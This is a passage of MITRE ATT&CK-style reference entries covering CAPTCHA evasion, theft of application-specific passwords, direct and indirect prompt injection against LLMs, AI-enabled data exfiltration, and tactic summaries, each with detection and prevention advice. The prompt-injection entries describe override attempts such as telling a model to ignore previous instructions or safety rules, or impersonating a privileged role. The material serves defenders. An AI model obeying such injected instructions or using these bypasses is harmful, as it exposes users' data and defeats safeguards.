Adversaries may employ various means to evade or complete automation checks. Automation checks distinguish human users from bot traffic and prevent bots from reaching the web pages protected by automation checks. For example, a user may be required to solve a CAPTCHA challenge before accessing a form or login page. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies.
Adversaries may pay for a service that forwards the CAPTCHA challenge to a remote human worker. The human service then solves the CAPTCHA on behalf of the bot. AI tools, such as CapSolver, can also be used to automatically solve CAPTCHA challenges.
Detect: No target-side behavioral Detection Strategy exists for CAPTCHA based solely on CAPTCHA telemetry.
Prevent:
- Filter Network Traffic: Use web application firewalls, bot-management controls, and application-layer traffic filtering to restrict automated access to protected resources.
- Network Intrusion Prevention: Deploy inline application-layer protections capable of identifying and preventing automated activity before requests reach protected application functionality.
Read more: https://attack.mitre.org/techniques/T1696

## T1696.001: Anti-Automation Evasion: Automate CAPTCHA Completion
names: t1696.001; automate captcha completion
Tactic: stealth
Adversaries may attempt to use bots to successfully solve CAPTCHA challenges. CAPTCHA challenges are typically used by defenders to detect and prevent bot and spam traffic from accessing protected webpages. CAPTCHAs are automated tests often placed before login screens or form fields. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies.
Detect: Successful CAPTCHA completion does not expose whether the challenge was solved manually, through automated tooling, through an AI-enabled solver, or through a third-party human-solving service.
Prevent:
- Network Intrusion Prevention: Configure inline bot-management and web application protections to continue enforcing automation controls after a client successfully completes a CAPTCHA.
- Filter Network Traffic: Do not treat successful CAPTCHA completion alone as sufficient evidence that subsequent activity is human-generated.
Read more: https://attack.mitre.org/techniques/T1696/001

## T1696.002: Anti-Automation Evasion: Avoid CAPTCHA
names: t1696.002; avoid captcha
Tactic: stealth
Adversaries may avoid CAPTCHA challenges by mimicking human behavior. Automation tests, such as CAPTCHA, are typically used by defenders to detect and prevent bot and spam traffic from accessing protected webpages. CAPTCHAs are often placed before login screens or form fields. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies.
Detect: No target-side behavioral Detection Strategy exists for Avoid CAPTCHA based solely on CAPTCHA telemetry.
Prevent:
- Filter Network Traffic: Apply bot-management and application-layer filtering independently of whether a CAPTCHA challenge is triggered.
- Network Intrusion Prevention: Deploy layered inline controls that prevent automated access based on observed request and session behavior rather than relying solely on challenge presentation.
Read more: https://attack.mitre.org/techniques/T1696/002

## T1697: Steal Application Specific Passwords
names: t1697; steal application specific passwords
Tactic: credential access
Adversaries may steal Application Specific Passwords (ASPs) to gain access to Valid Accounts, bypassing multifactor authentication (MFA) methods. ASPs are passwords typically used to give third-party applications or legacy devices (which do not support MFA methods) account access.
An adversary may socially engineer a user into providing an ASP (using methods like Phishing for Information), generate an ASP for an already compromised account, or obtain an ASP stored on a system. Afterward, adversaries may use the ASP to access Valid Accounts and, in some cases, maintain Persistence, bypassing any form of MFA set on the account.
Detect: Detect successful SaaS authentication through an application-specific or legacy credential mechanism from a source/client not previously associated with that account, correlated with new session establishment or subsequent access inconsistent with ApprovedASPUsage.
Prevent:
- User Training: ASPs can be obtained through social engineering, which your technique explicitly includes.
- Disable or Remove Feature or Program: Disable ASP functionality where modern authentication is available.
- Account Use Policies: Restrict authentication paths/clients/locations through which accounts using legacy/app-password authentication can authenticate.
- User Account Management: Restrict which users may create/use ASPs; disable ASP creation where unnecessary; remove existing ASPs.
Read more: https://attack.mitre.org/techniques/T1697

## T1698: Indirect Prompt Injection
names: t1698; indirect prompt injection
Tactic: execution
Adversaries may deliver malicious prompts to an LLM indirectly by embedding the prompts in content that the adversary expects may be processed by an LLM. These prompts can be included in web pages, documents, emails, tickets, code, or other sources that an agent, copilot, or other AI system may retrieve and process. When an LLM processes this content, the embedded instructions may cause the system to perform unintended behaviors.
Adversaries may use indirect prompt injection to Impair Autonomous Defenses, and for unauthorized execution of any capabilities available to the LLM.
Detect: An analyst observes an AI application retrieve or ingest lower-trust content containing instructions that attempt to redirect the application's behavior.
Prevent:
- Restrict File and Directory Permissions: Restrict AI agents to files, directories, repositories, and content stores required for their approved workflows.
- Privileged Account Management: Prevent AI agents processing untrusted or externally controlled content from automatically exercising privileged permissions.
- Execution Prevention: Prevent instructions contained in retrieved or externally supplied content from independently authorizing consequential agent actions.
- Network Segmentation: Restrict network resources and external destinations accessible to AI agents that process untrusted content.
Read more: https://attack.mitre.org/techniques/T1698

## T1699: Direct Prompt Injection
names: t1699; direct prompt injection
Tactic: execution
Adversaries may input malicious prompts directly into an LLM’s user interface. The prompts can be designed to bypass safeguards, manipulate context, override previous instructions, or coerce the LLM into unauthorized behavior.
Adversaries may use direct prompt injection to Generate Content prohibited by the LLM's guardrails or to induce the system to utilize its capabilities in unintended or prohibited ways. Adversaries may achieve this by instructing the LLM to ignore previous instructions or safety rules, or by impersonating a role such as a researcher or privileged user.
Detect: An analyst observes a user-originated instruction submitted to an AI application that attempts to override protected instructions or operational constraints.
Prevent:
- User Account Management: Associate AI interactions with authenticated identities and constrain AI-mediated actions to the permissions of the initiating user.
- Execution Prevention: Prevent user-supplied AI prompts from directly authorizing consequential actions.
- User Training: Train users responsible for AI-enabled systems to recognize attempts to manipulate system instructions, role boundaries, or safety controls through user-provided prompts and to independently validate consequential AI-generated actions.
- Privileged Account Management: Restrict access to privileged AI capabilities and require explicit authorization or human approval for AI-generated actions involving administrative functions, sensitive resources, or privileged tools.
Read more: https://attack.mitre.org/techniques/T1699

## T1700: AI-Enabled Exfiltration
names: t1700; ai-enabled exfiltration
Tactic: exfiltration
Adversaries may utilize Direct Prompt Injection, Indirect Prompt Injection or other methods to instruct enterprise AI agents to exfiltrate data. When enterprise systems incorporate the use of AI assistants or other AI agents, adversaries may abuse these systems to weaponize sanctioned tools available to the agent.
As an AI agent processes queries or ingests data, an injected prompt can cause the agent to use its tool connections in unauthorized or unintended ways. When AI agents are induced to exfiltrate data, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration to Code Repository or Exfiltration Over Web Service.
Detect: An analyst observes an AI-associated process access data outside $AuthorizedAIDataScope$, followed within $EndpointExfilWindow$ by transfer-capable execution and an outbound connection from the same lineage to a destination outside $AuthorizedAIEndpoints$.
Prevent:
- User Training: Employ user training to include the implications of AI agent use within corporate environments
- Application Isolation and Sandboxing: Ensuring that LLM/AI systems are contained to only within the organizational network with no outside access can contain the exfiltration of sensitive data to within an organizational network.
- Restrict File and Directory Permissions: Restrict file permissions to limit the exposure of sensitive data from AI agents.
Read more: https://attack.mitre.org/techniques/T1700

## TA0001: Initial Access (tactic)
names: ta0001; initial access tactic; initial access
The adversary is trying to get into your network.
Initial Access consists of techniques that use various entry vectors to gain their initial foothold within a network. Techniques used to gain a foothold include targeted spearphishing and exploiting weaknesses on public-facing web servers. Footholds gained through initial access may allow for continued access, like valid accounts and use of external remote services, or may be limited-use due to changing passwords.
Read more: https://attack.mitre.org/tactics/TA0001

## TA0002: Execution (tactic)
names: ta0002; execution tactic
The adversary is trying to run malicious code or instructions on a system.
Execution consists of techniques that result in adversary-controlled code running on a local or remote system. Techniques that run malicious code are often paired with techniques from all other tactics to achieve broader goals, like exploring a network or stealing data. For example, an adversary might use a remote access tool to run a PowerShell script that does Remote System Discovery.
Read more: https://attack.mitre.org/tactics/TA0002

## TA0003: Persistence (tactic)
names: ta0003; persistence tactic
The adversary is trying to maintain their foothold.
Persistence consists of techniques that adversaries use to keep access to systems across restarts, changed credentials, and other interruptions that could cut off their access. Techniques used for persistence include any access, action, or configuration changes that let them maintain their foothold on systems, such as replacing or hijacking legitimate code or adding startup code.
Read more: https://attack.mitre.org/tactics/TA0003

## TA0004: Privilege Escalation (tactic)
names: ta0004; privilege escalation tactic; privilege escalation
The adversary is trying to gain higher-level permissions.
Privilege Escalation consists of techniques that adversaries use to gain higher-level permissions on a system or network. Adversaries can often enter and explore a network with unprivileged access but require elevated permissions to follow through on their objectives. Common approaches are to take advantage of system weaknesses, misconfigurations, and vulnerabilities. Examples of elevated access include:
* SYSTEM/root level
* local administrator
* user account with admin-like access
* user accounts with access to specific system or perform specific function
These techniques often overlap with Persistence techniques, as OS features that let an adversary persist can execute in an elevated context.
Read more: https://attack.mitre.org/tactics/TA0004

## TA0005: Stealth (tactic)
names: ta0005; stealth tactic
The adversary is trying to hide and conceal their actions, appearing as normal behavior.
Stealth consists of techniques that reduce the likelihood of detection by blending in with legitimate activity or minimizing observable signals. These techniques are characterized by concealment behaviors, such as avoiding, obfuscating, or mimicking normal operations, without modifying security controls or compromising collection and monitoring feeds. The goal is to remain indistinguishable from benign activity while leaving defensive systems intact.
Read more: https://attack.mitre.org/tactics/TA0005

## TA0006: Credential Access (tactic)
names: ta0006; credential access tactic; credential access
The adversary is trying to steal account names and passwords.
Credential Access consists of techniques for stealing credentials like account names and passwords. Techniques used to get credentials include keylogging or credential dumping. Using legitimate credentials can give adversaries access to systems, make them harder to detect, and provide the opportunity to create more accounts to help achieve their goals.
Read more: https://attack.mitre.org/tactics/TA0006

## TA0007: Discovery (tactic)
names: ta0007; discovery tactic
The adversary is trying to figure out your environment.
Discovery consists of techniques an adversary may use to gain knowledge about the system and internal network. These techniques help adversaries observe the environment and orient themselves before deciding how to act. They also allow adversaries to explore what they can control and what’s around their entry point in order to discover how it could benefit their current objective. Native operating system tools are often used toward this post-compromise information-gathering objective.
Read more: https://attack.mitre.org/tactics/TA0007

## TA0008: Lateral Movement (tactic)
names: ta0008; lateral movement tactic; lateral movement
The adversary is trying to move through your environment.
Lateral Movement consists of techniques that adversaries use to enter and control remote systems on a network. Following through on their primary objective often requires exploring the network to find their target, then pivoting through multiple systems and accounts to gain access to it. Adversaries might install their own remote access tools to accomplish Lateral Movement or use legitimate credentials with native network and operating system tools, which may be stealthier.
Read more: https://attack.mitre.org/tactics/TA0008

## TA0009: Collection (tactic)
names: ta0009; collection tactic
The adversary is trying to gather data of interest to their goal.
Collection consists of techniques adversaries may use to gather information and the sources information is collected from that are relevant to following through on the adversary's objectives. Frequently, the next goal after collecting data is to either steal (exfiltrate) the data or to use the data to gain more information about the target environment. Common target sources include various drive types, browsers, audio, video, and email. Common collection methods include capturing screenshots and keyboard input.
Read more: https://attack.mitre.org/tactics/TA0009

## TA0010: Exfiltration (tactic)
names: ta0010; exfiltration tactic
The adversary is trying to steal data.
Exfiltration consists of techniques that adversaries may use to steal data from your network. Once they’ve collected data, adversaries often package it to avoid detection while removing it. This can include compression and encryption. Techniques for getting data out of a target network typically include transferring it over their command and control channel or an alternate channel and may also include putting size limits on the transmission.
Read more: https://attack.mitre.org/tactics/TA0010

## TA0011: Command and Control (tactic)
names: ta0011; command and control tactic; command and control
The adversary is trying to communicate with compromised systems to control them.
Command and Control consists of techniques that adversaries may use to communicate with systems under their control within a victim network. Adversaries commonly attempt to mimic normal, expected traffic to avoid detection. There are many ways an adversary can establish command and control with various levels of stealth depending on the victim’s network structure and defenses.
Read more: https://attack.mitre.org/tactics/TA0011

## TA0040: Impact (tactic)
names: ta0040; impact tactic
The adversary is trying to manipulate, interrupt, or destroy your systems and data.
Impact consists of techniques that adversaries use to disrupt availability or compromise integrity by manipulating business and operational processes. Techniques used for impact can include destroying or tampering with data. In some cases, business processes can look fine, but may have been altered to benefit the adversaries’ goals. These techniques might be used by adversaries to follow through on their end goal or to provide cover for a confidentiality breach.
Read more: https://attack.mitre.org/tactics/TA0040

## TA0042: Resource Development (tactic)
names: ta0042; resource development tactic; resource development
The adversary is trying to establish resources they can use to support operations.
Resource Development consists of techniques that involve adversaries creating, purchasing, or compromising/stealing resources that can be used to support targeting. Such resources include infrastructure, accounts, or capabilities. These resources can be leveraged by the adversary to aid in other phases of the adversary lifecycle, such as using purchased domains to support Command and Control, email accounts for phishing as a part of Initial Access, or stealing code signing certificates to help with Defense Evasion.
Read more: https://attack.mitre.org/tactics/TA0042

## TA0043: Reconnaissance (tactic)
names: ta0043; reconnaissance tactic
The adversary is trying to gather information they can use to plan future operations.
Reconnaissance consists of techniques that involve adversaries actively or passively gathering information that can be used to support targeting. Such information may include details of the victim organization, infrastructure, or staff/personnel. This information can be leveraged by the adversary to aid in other phases of the adversary lifecycle, such as using gathered information to plan and execute Initial Access, to scope and prioritize post-compromise objectives, or to drive and lead further Reconnaissance efforts.
Read more: https://attack.mitre.org/tactics/TA0043

## TA0112: Defense Impairment (tactic)
names: ta0112; defense impairment tactic; defense impairment
The adversary is trying to break security mechanisms, pipelines, and tooling so defenders can’t see or trust what’s happening.
Defense Impairment consists of techniques that degrade, disable, or undermine the effectiveness and trustworthiness of security controls and monitoring mechanisms. These techniques are characterized by direct interference with defensive systems. The goal is to reduce defenders’ ability to detect, interpret, or respond to adversary activity.
Read more: https://attack.mitre.org/tactics/TA0112
